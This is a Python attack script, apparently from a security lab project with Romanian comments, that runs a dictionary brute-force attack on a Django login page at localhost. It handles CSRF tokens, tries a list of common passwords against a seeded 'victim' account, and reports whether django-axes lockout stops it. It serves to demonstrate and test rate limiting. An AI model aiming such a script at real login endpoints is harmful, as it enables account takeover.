#!/usr/bin/env python3
"""
ATAC 4.3 - Brute force / lipsa rate limiting
=============================================

Incearca multe parole rapid impotriva endpoint-ului /accounts/login/.
In v1 nu exista nicio limita -> dictionary attack reuseste in cateva
zeci de incercari pentru parola 'password'.
In v2 dupa 5 esecuri django-axes blocheaza userul -> atacul esueaza.

Folosire:
    python3 attacks/03_brute_force.py [username]
"""
import requests
import re
import sys
import time

BASE = 'http://localhost:8000'
LOGIN = f'{BASE}/accounts/login/'

# Mini dictionary - in real life it would be 14M+ from rockyou.txt
PASSWORDS = [
    '123456', 'admin', 'qwerty', 'letmein', 'welcome',
    'monkey', '12345678', 'password1', 'iloveyou', 'sunshine',
    'master', 'shadow', '111111', 'superman', 'football',
    'trustno1', 'dragon', 'baseball', 'abc123', 'mustang',
    'access', 'flower', 'hello', 'freedom', 'whatever',
    'qazwsx', 'pass', 'computer', 'soccer', 'killer',
    'password',  # the one that should hit for the seeded 'victim' user
]


def get_csrf(session):
    r = session.get(LOGIN)
    m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r.text)
    return m.group(1) if m else None


def try_login(username, password):
    s = requests.Session()
    csrf = get_csrf(s)
    r = s.post(LOGIN, data={
        'csrfmiddlewaretoken': csrf,
        'username': username,
        'password': password,
    }, headers={'Referer': LOGIN}, allow_redirects=False)
    return r.status_code, r.text


def main():
    username = sys.argv[1] if len(sys.argv) > 1 else 'victim'
    print('=' * 60)
    print(f'  ATTACK 4.3 - Brute force on user: {username}')
    print('=' * 60)
    start = time.time()
    for i, pw in enumerate(PASSWORDS, 1):
        code, body = try_login(username, pw)
        if code in (302, 301):
            elapsed = time.time() - start
            print(f'  [+] HIT! attempt={i:3d} password={pw!r} time={elapsed:.2f}s')
            print('  >>> VULNERABILITY CONFIRMED: brute force succeeded.')
            return 0
        # Detect lockout (django-axes returns 403 with specific text)
        if 'too many' in body.lower() or 'locked' in body.lower() or code == 403:
            print(f'  [!] LOCKED OUT after {i} attempts (axes blocked us).')
            print('  >>> SECURE: account locked, brute force failed.')
            return 0
        print(f'  [-] attempt={i:3d} password={pw!r:20s} status={code}')
    print('  >>> Dictionary exhausted, no hit.')


if __name__ == '__main__':
    sys.exit(main() or 0)
